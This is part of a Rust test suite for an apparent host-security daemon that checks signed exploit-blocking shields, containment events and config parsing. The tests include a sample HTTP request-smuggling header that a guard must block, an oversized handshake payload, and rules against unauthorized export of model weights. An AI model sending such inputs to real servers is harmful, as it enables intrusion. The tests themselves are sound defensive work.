                .expect("obs");
            if matches!(v, WatchdogVerdict::Detached(_)) {
                detached = true;
                break;
            }
        }
        assert!(detached);

        // Drain broadcast receiver and assert all 5 ContainmentEventKind variants arrived in order.
        let mut received_events = Vec::new();
        while let Ok(ev) = rx.try_recv() {
            received_events.push(ev);
        }
        assert_eq!(received_events.len(), 5);
        let kinds: Vec<ContainmentEventKind> = received_events.iter().map(|e| e.kind).collect();
        assert_eq!(
            kinds,
            vec![
                ContainmentEventKind::SnifferAlert,
                ContainmentEventKind::ContainmentPlan,
                ContainmentEventKind::ContainmentTrigger,
                ContainmentEventKind::KillSignalEmitted,
                ContainmentEventKind::WatchdogDetached,
            ]
        );
        for (idx, ev) in received_events.iter().enumerate() {
            assert_eq!(ev.seq, (idx as u64) + 1);
        }
        assert_eq!(daemon.recent_events(0, 64), received_events);

        let _ = caplock_stop.send(true);
        let _ = caplock_handle.await;
    }

    #[test]
    fn readiness_detail_reflects_backpressure_watchdog_bundle_and_shutdown_subsystems() {
        let tmp = TempDir::new().expect("tempdir");
        let (proc_root, sys_root) = create_hermetic_ebpf_roots(tmp.path(), true);
        let ironforge_sk = test_key(0x33);
        let node_sk = test_key(0x44);

        let stmt = build_sample_build_trust_bundle();
        let dsse = sign_build_trust_bundle(&stmt, &ironforge_sk).expect("sign bundle");
        let bundle_path = tmp.path().join("bundle.dsse.json");
        fs::write(&bundle_path, serde_json::to_vec(&dsse).expect("json")).expect("write");

        let daemon = BulkheadDaemon::new(DaemonConfig {
            ebpf_mode: EbpfMode::Strict,
            proc_root,
            sys_root,
            bundle_path: Some(bundle_path),
            ironforge_verifying_key: Some(ironforge_sk.verifying_key()),
            node_signing_key: node_sk.clone(),
            bee_shields_enabled: true,
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        daemon.set_trigger_sock_ready(true);
        daemon.set_ringbuf_fill_pct(85);

        let d1 = daemon.readiness_detail();
        assert!(d1.ready);
        assert_eq!(d1.subsystems.ebpf_preflight.status, "full_ebpf");
        assert_eq!(d1.subsystems.ringbuf_backpressure.status, "throttling");
        assert_eq!(d1.subsystems.build_trust_bundle.status, "verified");
        assert_eq!(d1.subsystems.bee_watchdogs.status, "idle");

        // Register watchdog and trip it to confirm bee_watchdogs reflects detachment.
        let spec = BeeStaticTemplateSpec {
            template_version: BEE_TEMPLATE_VERSION_V1.to_owned(),
            is_static_template: true,
            rules: vec![BeeStaticPredicateRule::PayloadMaxLen {
                symbol: "SSL_do_handshake".to_owned(),
                max_bytes: 4096,
            }],
        };
        let mut bee = BeeShieldManifest {
            schema: BEE_MANIFEST_SCHEMA_V1.to_owned(),
            shield_id: "bee-readyz-wd-v1".to_owned(),
            cve_id: "CVE-2026-41022".to_owned(),
            kev_catalog_entry: true,
            disclosure_date: "2026-12-18".to_owned(),
            target_purl: "pkg:deb/debian/openssl@3.0.11".to_owned(),
            target_symbols: vec!["SSL_do_handshake".to_owned()],
            target_elf_build_ids: vec![],
            enforcement_backend: BeeBackend::EbpfLsm,
            artifact_path: "shield.template.json".to_owned(),
            artifact_blake3: spec.blake3_digest().expect("digest"),
            predicate_summary: "Bound TLS ClientHello".to_owned(),
            expected_deny_status_codes: vec![400, 403],
            shadow_gate_policy: BeeShadowPolicy {
                min_auth_cohort_samples: 100,
                max_benign_divergence_pct: 0.0,
                max_cpu_overhead_pct: 5.0,
                watchdog_detach_ms: 10,
            },
            issued_at: now_unix_secs().saturating_sub(60),
            expires_at: now_unix_secs() + 14 * 86_400 - 60,
            ttl_days: 14,
            publisher_id: "https://shields.bulkhead.dev/kev-feed".to_owned(),
            sig: String::new(),
        };
        bee.sign(&node_sk).expect("sign bee");
        daemon.register_bee_watchdog(&bee, 1).expect("register wd");
        assert_eq!(
            daemon.readiness_detail().subsystems.bee_watchdogs.status,
            "active"
        );

        let now_ms = now_unix_ms();
        for i in 0..50u64 {
            let v = daemon
                .record_watchdog_observation(
                    &bee.shield_id,
                    &WatchdogObservation {
                        cohort: TrafficCohort::AuthenticatedBenign {
                            spiffe_id: "spiffe://acme.prod/ns/web/sa/checkout".to_owned(),
                            session_id: Some(format!("rz-{i}")),
                        },
                        status_code: 500,
                        latency_us: 1_000,
                        blocked_by_shield: false,
                        timestamp_ms: now_ms + i,
                    },
                )
                .expect("obs");
            if matches!(v, WatchdogVerdict::Detached(_)) {
                break;
            }
        }
        let d2 = daemon.readiness_detail();
        assert!(!d2.subsystems.bee_watchdogs.ready);
        assert_eq!(d2.subsystems.bee_watchdogs.status, "detached");

        daemon.mark_shutting_down();
        let d3 = daemon.readiness_detail();
        assert!(!d3.ready);
        assert_eq!(d3.subsystems.trigger_uds.status, "shutting_down");
    }

    #[tokio::test]
    async fn events_http_endpoint_empty_ndjson_and_zero_limit() {
        let daemon = BulkheadDaemon::new(DaemonConfig::default()).expect("init daemon");
        let srv = daemon
            .spawn_metrics_server("127.0.0.1:0".parse().expect("addr"))
            .await
            .expect("spawn metrics");

        let r_ndjson = send_raw_http(
            srv.local_addr(),
            b"GET /events?format=ndjson HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(r_ndjson.starts_with("HTTP/1.1 200 OK\r\n"));
        assert!(r_ndjson.contains("Content-Type: application/x-ndjson\r\n"));
        let (_, body) = r_ndjson.split_once("\r\n\r\n").expect("split");
        assert!(body.is_empty());

        let r_zero = send_raw_http(
            srv.local_addr(),
            b"GET /events?limit=0 HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(r_zero.starts_with("HTTP/1.1 200 OK\r\n"));
        let (_, zero_body) = r_zero.split_once("\r\n\r\n").expect("split");
        let env: ContainmentEventsResponse = serde_json::from_str(zero_body).expect("json");
        assert_eq!(env.limit, 0);
        assert_eq!(env.count, 0);
        assert!(env.events.is_empty());

        srv.shutdown().await;
    }

    #[tokio::test]
    async fn events_ring_stays_strictly_bounded_under_300_event_burst() {
        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Observe,
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        let now_ms = now_unix_ms();
        for i in 0..300u64 {
            let canary = CausalEdge {
                ts_ns: (now_ms + i).saturating_mul(1_000_000),
                cgroup_id: 55,
                pid_tgid: pack_pid_tgid(9500 + (i as u32 % 8)),
                parent_pid_tgid: pack_pid_tgid(1),
                obj_id: 0xCAFE,
                lineage_epoch: 0x3333_0000_0000_0000 + i,
                taint_c: 0,
                taint_i: TAINT_I_UNTRUSTED,
                op_code: CausalOpCode::Canary.as_u8(),
                flags: 0,
                lineage_flags: 0,
                _reserved: [0; 6],
            };
            let _ = daemon
                .ingest_causal_edge(&canary, &EdgeEnrichment::default(), None)
                .await
                .expect("ingest");
        }

        let all = daemon.recent_events(0, 1_000);
        assert_eq!(all.len(), MAX_RETAINED_CONTAINMENT_EVENTS);
        assert_eq!(all.first().expect("first").seq, 45);
        assert_eq!(all.last().expect("last").seq, 300);

        let page = daemon.events_response(0, DEFAULT_EVENTS_LIMIT);
        assert_eq!(page.total_recorded, 300);
        assert_eq!(page.retained, MAX_RETAINED_CONTAINMENT_EVENTS);
        assert_eq!(page.latest_seq, 300);
        assert_eq!(page.count, DEFAULT_EVENTS_LIMIT);
        assert_eq!(page.events.first().expect("first").seq, 237);
        assert_eq!(page.events.last().expect("last").seq, 300);
    }

    #[test]
    fn v05_strict_config_rejects_unknown_fields_and_accepts_shearwall_v02_golden() {
        // 1. Frozen SHEARWALL v0.2.0 bulkhead-hardening.toml (4 sections) MUST parse cleanly.
        let shearwall_v02_golden = r#"
[daemon]
mode = "observe"
ebpf_mode = "auto"
shadow_sim = true
ram_kev = true
max_blast_pct = 5.0
ringbuf_backpressure_pct = 70
arena_max_mb = 80
node_spiffe_id = "spiffe://bulkhead.local/ns/sec/sa/bulkheadd"

[ipc]
trigger_socket = "/run/bulkhead/trigger.sock"
caplock_control_socket = "/run/caplock/control.sock"

[shields]
post_disclosure_bee_enabled = true
max_ttl_days = 14
require_auth_cohort_shadow = true
auth_cohort_watchdog_ms = 10

[telemetry]
ocsf_export_endpoint = "file:///var/log/bulkhead/ocsf.ndjson.gz"
siem_compression_enabled = true
metrics_addr = "127.0.0.1:9464"
"#;
        let cfg = DaemonConfig::from_toml_str(shearwall_v02_golden)
            .expect("SHEARWALL v0.2.0 golden config must parse");
        assert_eq!(cfg.mode, DaemonMode::Observe);
        assert!(cfg.shadow_sim);
        assert!(cfg.ram_kev);
        assert!(cfg.bee_shields_enabled);
        assert_eq!(cfg.shield_max_ttl_days, 14);
        assert_eq!(cfg.auth_cohort_watchdog_ms, 10);
        assert!(cfg.siem_compression_enabled);
        assert_eq!(
            cfg.ocsf_export_endpoint.as_deref(),
            Some("file:///var/log/bulkhead/ocsf.ndjson.gz")
        );

        // 2. Extended 6-section config with [kspp_alignment] + [frontier_vault] MUST parse cleanly.
        let extended = format!(
            "{shearwall_v02_golden}\n\
[kspp_alignment]\n\
unprivileged_bpf_disabled = 2\n\
bpf_jit_harden = 2\n\
scoped_capabilities = [\"CAP_BPF\", \"CAP_PERFMON\", \"CAP_SYS_PTRACE\"]\n\
conflict_dag_note = \"Preserve scoped CAP_BPF for bulkheadd.\"\n\n\
[frontier_vault]\n\
monitor_weight_mmap_reads = true\n\
block_unauthorized_checkpoint_egress = true\n\
enforce_gpu_hbm_epilog_verification = true\n\
rand_sl_tier = \"SL5\"\n"
        );
        let ext_cfg = DaemonConfig::from_toml_str(&extended)
            .expect("extended SHEARWALL T5 config must parse");
        assert!(ext_cfg.kspp_alignment.is_some());
        assert!(ext_cfg.frontier_vault.monitor_weight_mmap_reads);
        assert!(ext_cfg.frontier_vault.block_unauthorized_checkpoint_egress);
        assert_eq!(ext_cfg.frontier_vault.rand_sl_tier.as_deref(), Some("SL5"));

        // 3. Unknown top-level key, unknown nested key, and legacy fake [agent]/[containment] tables
        // MUST fail closed under #[serde(deny_unknown_fields)]!
        for bad in [
            "unknown_root = true\n",
            "[daemon]\nmode = \"observe\"\ntypo_shadow = true\n",
            "[ipc]\ntrigger_sock_typo = \"/tmp/x.sock\"\n",
            "[shields]\nmax_ttl_hours = 12\n",
            "[telemetry]\ncompression = true\n",
            "[kspp_alignment]\nextra_field = 1\n",
            "[frontier_vault]\nunknown_vault = true\n",
            "[agent]\nschema_version = \"bulkhead.hardening/v1\"\n",
            "[containment]\ndinic_mincut_enabled = true\n",
        ] {
            assert!(
                DaemonConfig::from_toml_str(bad).is_err(),
                "expected strict config rejection for:\n{bad}"
            );
        }
    }

    #[tokio::test]
    async fn v05_all_five_wired_config_fields_drive_real_runtime_behavior() {
        let tmp = TempDir::new().expect("tempdir");
        let node_sk = test_key(0x44);
        let pub_sk = test_key(0x66);
        let caplock_sk = test_key(0x55);

        // --- 1. `bee_shields_enabled = false` fails closed; `true` enforces max_ttl_days + expiry ---
        let disabled_daemon = BulkheadDaemon::new(DaemonConfig {
            bee_shields_enabled: false,
            node_signing_key: node_sk.clone(),
            ..DaemonConfig::default()
        })
        .expect("init disabled daemon");

        let spec = BeeStaticTemplateSpec {
            template_version: BEE_TEMPLATE_VERSION_V1.to_owned(),
            is_static_template: true,
            rules: vec![BeeStaticPredicateRule::PayloadMaxLen {
                symbol: "SSL_do_handshake".to_owned(),
                max_bytes: 128,
            }],
        };
        let spec_bytes = spec.to_bytes().expect("spec bytes");
        let now_sec = now_unix_secs();

        let make_bee = |shield_id: &str, ttl_days: u8, issued_at: u64, expires_at: u64| {
            let mut m = BeeShieldManifest {
                schema: BEE_MANIFEST_SCHEMA_V1.to_owned(),
                shield_id: shield_id.to_owned(),
                cve_id: "CVE-2026-41022".to_owned(),
                kev_catalog_entry: true,
                disclosure_date: "2026-12-18".to_owned(),
                target_purl: "pkg:deb/debian/openssl@3.0.11".to_owned(),
                target_symbols: vec!["SSL_do_handshake".to_owned()],
                target_elf_build_ids: vec![],
                enforcement_backend: BeeBackend::EbpfLsm,
                artifact_path: "shield.template.json".to_owned(),
                artifact_blake3: bulkhead_protocol::blake3_digest_str(&spec_bytes),
                predicate_summary: "Bound ClientHello <= 128B".to_owned(),
                expected_deny_status_codes: vec![400, 403],
                shadow_gate_policy: BeeShadowPolicy {
                    min_auth_cohort_samples: 100,
                    max_benign_divergence_pct: 0.0,
                    max_cpu_overhead_pct: 5.0,
                    watchdog_detach_ms: 10,
                },
                issued_at,
                expires_at,
                ttl_days,
                publisher_id: "https://shields.bulkhead.dev/kev-feed".to_owned(),
                sig: String::new(),
            };
            m.sign(&pub_sk).expect("sign bee");
            m
        };

        let m_7d = make_bee(
            "bee-v05-ttl-7d",
            7,
            now_sec.saturating_sub(60),
            now_sec + 7 * 86_400 - 60,
        );
        let mut admitted_7d = bulkhead_kev::BeeAdmissionVerifier::new()
            .verify_and_compile(&m_7d, &spec_bytes, &pub_sk.verifying_key(), now_sec)
            .expect("verify 7d");
        admitted_7d.promote_to_enforcing();

        // Disabled -> ShieldsDisabled error
        let err = disabled_daemon
            .register_bee_shield(admitted_7d.clone())
            .expect_err("must fail closed when bee_shields_enabled = false");
        assert!(matches!(err, DaemonError::ShieldsDisabled));

        // --- 2. Enabled daemon with `shield_max_ttl_days = 7`, `shadow_sim = true`,
        // `siem_compression_enabled = true`, and real `ocsf_export_endpoint` ---
        let ocsf_gz_path = tmp.path().join("ocsf/findings.ndjson.gz");
        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Observe,
            shadow_sim: true,
            bee_shields_enabled: true,
            shield_max_ttl_days: 7,
            auth_cohort_watchdog_ms: 10,
            siem_compression_enabled: true,
            ocsf_export_endpoint: Some(format!("file://{}", ocsf_gz_path.display())),
            node_signing_key: node_sk.clone(),
            caplock_verifying_key: Some(caplock_sk.verifying_key()),
            ..DaemonConfig::default()
        })
        .expect("init v05 daemon");

        // Reject shield exceeding configured max_ttl_days (14d > 7d)
        let m_14d = make_bee(
            "bee-v05-ttl-14d",
            14,
            now_sec.saturating_sub(60),
            now_sec + 14 * 86_400 - 60,
        );
        let admitted_14d = bulkhead_kev::BeeAdmissionVerifier::new()
            .verify_and_compile(&m_14d, &spec_bytes, &pub_sk.verifying_key(), now_sec)
            .expect("verify 14d");
        let ttl_err = daemon
            .register_bee_shield(admitted_14d)
            .expect_err("must reject 14d shield when shield_max_ttl_days=7");
        assert!(matches!(ttl_err, DaemonError::ShieldPolicyViolation(_)));

        // Admit valid 7d shield & evaluate live payload -> Deny + BeeShieldHit event
        daemon
            .register_bee_shield(admitted_7d)
            .expect("register 7d shield");
        assert_eq!(daemon.active_bee_shields().len(), 1);
        let hit = daemon
            .evaluate_active_bee_shields(&bulkhead_kev::BeeEvaluationInput {
                symbol: Some("SSL_do_handshake".to_owned()),
                payload: vec![0x41; 256],
                ..Default::default()
            })
            .expect("shield must deny oversized payload");
        assert_eq!(hit.0, "bee-v05-ttl-7d");

        // Also register an EnvoyWasm shield and verify real wasmi enforcement!
        let wasm_bytes = bulkhead_kev::build_reference_http_guard_envoy_wasm();
        let mut wasm_manifest = BeeShieldManifest {
            schema: BEE_MANIFEST_SCHEMA_V1.to_owned(),
            shield_id: "bee-v05-wasm-v1".to_owned(),
            cve_id: "CVE-2026-41099".to_owned(),
            kev_catalog_entry: true,
            disclosure_date: "2026-12-18".to_owned(),
            target_purl: "pkg:generic/envoy@1.32.0".to_owned(),
            target_symbols: vec!["caisson_inspect_frame".to_owned()],
            target_elf_build_ids: vec![],
            enforcement_backend: BeeBackend::EnvoyWasm,
            artifact_path: "shield.wasm".to_owned(),
            artifact_blake3: bulkhead_protocol::blake3_digest_str(&wasm_bytes),
            predicate_summary: "Reject HTTP/1.1 Transfer-Encoding smuggling via wasmi".to_owned(),
            expected_deny_status_codes: vec![400, 403],
            shadow_gate_policy: BeeShadowPolicy {
                min_auth_cohort_samples: 100,
                max_benign_divergence_pct: 0.0,
                max_cpu_overhead_pct: 5.0,
                watchdog_detach_ms: 10,
            },
            issued_at: now_sec.saturating_sub(60),
            expires_at: now_sec + 3 * 86_400 - 60,
            ttl_days: 3,
            publisher_id: "https://shields.bulkhead.dev/kev-feed".to_owned(),
            sig: String::new(),
        };
        wasm_manifest.sign(&pub_sk).expect("sign wasm manifest");
        let wasm_verifier =
            bulkhead_kev::BeeAdmissionVerifier::with_config(bulkhead_kev::BeeAdmissionConfig {
                allow_verified_envoy_wasm: true,
                ..bulkhead_kev::BeeAdmissionConfig::default()
            });
        let admitted_wasm = wasm_verifier
            .verify_envoy_wasm_and_admit(
                &wasm_manifest,
                &wasm_bytes,
                &pub_sk.verifying_key(),
                now_sec,
            )
            .expect("verify envoy wasm");
        daemon
            .register_bee_envoy_wasm_shield(admitted_wasm)
            .expect("register wasm shield");
        assert_eq!(daemon.active_bee_shields().len(), 2);

        let wasm_deny = daemon
            .evaluate_active_envoy_wasm_shields(
                b"POST /checkout HTTP/1.1\r\nHost: prod\r\nTransfer-Encoding: chunked\r\n\r\n",
                bulkhead_kev::DEFAULT_ENVOY_WASM_MAX_FUEL,
            )
            .expect("wasm shield must block HTTP Transfer-Encoding smuggling");
        assert_eq!(wasm_deny.0, "bee-v05-wasm-v1");
        assert_eq!(wasm_deny.1.status_code, 400);
        assert!(daemon
            .evaluate_active_envoy_wasm_shields(
                b"GET /healthz HTTP/1.1\r\n\r\n",
                bulkhead_kev::DEFAULT_ENVOY_WASM_MAX_FUEL,
            )
            .is_none());

        // TTL Expiry Watchdog: advancing `now_secs` past `expires_at` revokes BOTH shields cleanly!
        let revoked = daemon.sweep_expired_bee_shields(now_sec + 8 * 86_400);
        assert_eq!(revoked.len(), 2);
        assert!(daemon.active_bee_shields().is_empty());
        assert_eq!(daemon.metrics_snapshot().shields_expired_revoked, 2);
        assert_eq!(daemon.metrics_snapshot().active_shields, 0);

        // --- 3. `shadow_sim = true` in Observe mode computes live ShadowSimDiffMetrics
        // AND exports gzip-framed OCSF finding to `ocsf_export_endpoint`! ---
        let trig = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock",
            "0194b8f27c417e20",
            "spiffe://acme.prod/ns/agents/sa/triage",
            pack_pid_tgid(8001),
            ContainmentTriggerReason::CheatCanaryHit,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000002",
            now_unix_ms(),
            &caplock_sk,
        )
        .expect("sign trig");
        let (ack, exec) = daemon.handle_containment_trigger(trig).await;
        assert_eq!(ack.status, "ok");
        let exec = exec.expect("Observe mode computes shadow containment plan");
        assert_eq!(
            exec.delivered_kill_signals, 0,
            "Observe mode must not deliver kills"
        );
        assert!(
            daemon.status_snapshot().soft_fenced_pids.is_empty(),
            "Observe mode must not soft-fence live PIDs"
        );

        let diff = daemon
            .last_shadow_sim_diff()
            .expect("shadow_sim=true must populate ShadowSimDiffMetrics");
        assert!(diff.airlock_healthy_preserved_pct >= diff.naive_quarantine_healthy_pct);
        let msnap = daemon.metrics_snapshot();
        assert!(msnap.shadow_sim_runs >= 1);
        assert!(msnap.ocsf_exports_succeeded >= 1);
        assert_eq!(msnap.ocsf_exports_failed, 0);

        // Verify the exported OCSF file is genuinely gzip-compressed (magic 1f 8b) and valid JSON!
        let raw_gz = fs::read(&ocsf_gz_path).expect("read exported ocsf.ndjson.gz");
        assert!(raw_gz.starts_with(&[0x1f, 0x8b]), "expected gzip framing");
        let mut decoder = flate2::read::GzDecoder::new(&raw_gz[..]);
        let mut json_text = String::new();
        use std::io::Read as _;
        decoder.read_to_string(&mut json_text).expect("gunzip ocsf");
        assert!(json_text.contains(bulkhead_protocol::OCSF_SECURITY_FINDING_SCHEMA_V1));

        // --- 4. `siem_compression_enabled = false` emits 1:1 uncompressed raw edges & plain OCSF ---
        let plain_ocsf_path = tmp.path().join("ocsf/plain.ndjson");
        let raw_daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Observe,
            siem_compression_enabled: false,
            ocsf_export_endpoint: Some(format!("file://{}", plain_ocsf_path.display())),
            node_signing_key: node_sk,
            ..DaemonConfig::default()
        })
        .expect("init uncompressed daemon");

        let now_ms = now_unix_ms();
        for i in 0..10u64 {
            let e = CausalEdge {
                ts_ns: (now_ms + i).saturating_mul(1_000_000),
                cgroup_id: 77,
                pid_tgid: pack_pid_tgid(7001),
                parent_pid_tgid: pack_pid_tgid(1),
                obj_id: 500,
                lineage_epoch: 0,
                taint_c: 0,
                taint_i: TAINT_I_SIGNED,
                op_code: CausalOpCode::Tls.as_u8(),
                flags: 0,
                lineage_flags: 0,
                _reserved: [0; 6],
            };
            let _ = raw_daemon
                .ingest_causal_edge(
                    &e,
                    &EdgeEnrichment {
                        proc_path: Some("/usr/bin/app".to_owned()),
                        sink_uri: Some("tls://api:443".to_owned()),
                        matches_baseline: Some(true),
                        ..Default::default()
                    },
                    None,
                )
                .await
                .expect("ingest raw");
        }
        let (raw_sg, raw_metrics) = raw_daemon.flush_siem_subgraph().expect("flush raw");
        assert_eq!(raw_metrics.raw_events_ingested, 10);
        assert_eq!(raw_metrics.compressed_edges_emitted, 10);
        assert_eq!(raw_sg.edges.len(), 10);
        assert!((raw_metrics.event_reduction_ratio - 0.0).abs() < 1e-6);

        // Plain OCSF export (uncompressed NDJSON)
        let canary = CausalEdge {
            ts_ns: (now_ms + 50).saturating_mul(1_000_000),
            cgroup_id: 77,
            pid_tgid: pack_pid_tgid(7002),
            parent_pid_tgid: pack_pid_tgid(1),
            obj_id: 0xCAFE,
            lineage_epoch: 0x4444_0000_0000_0001,
            taint_c: 0,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Canary.as_u8(),
            flags: 0,
            lineage_flags: 0,
            _reserved: [0; 6],
        };
        let _ = raw_daemon
            .ingest_causal_edge(&canary, &EdgeEnrichment::default(), None)
            .await
            .expect("ingest canary");
        let plain_bytes = fs::read(&plain_ocsf_path).expect("read plain ocsf");
        assert!(
            !plain_bytes.starts_with(&[0x1f, 0x8b]),
            "must NOT be gzipped"
        );
        let plain_str = String::from_utf8(plain_bytes).expect("utf8");
        assert!(plain_str.contains(bulkhead_protocol::OCSF_SECURITY_FINDING_SCHEMA_V1));
    }
}
